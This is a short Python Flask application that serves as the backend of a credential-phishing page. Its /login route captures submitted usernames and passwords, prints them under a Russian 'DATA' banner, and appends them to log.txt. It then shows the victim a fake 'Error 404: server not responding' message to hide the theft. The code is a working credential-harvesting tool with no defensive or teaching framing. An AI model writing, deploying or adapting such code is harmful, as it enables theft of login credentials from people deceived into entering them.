from flask import Flask, render_template, request

app = Flask(__name__)

@app.route('/')
def index():
    return render_template('index.html')

@app.route('/login', methods=['POST'])
def login():
    u = request.form.get('user')
    p = request.form.get('pass')
    print(f"\n[!] ДАННЫЕ: {u} | {p}\n")
    with open("log.txt", "a") as f:
        f.write(f"Login: {u} | Pass: {p}\n")
    return "<h1>Ошибка 404: Сервер не отвечает</h1>"

if __name__ == '__main__':
    app.run(port=5000)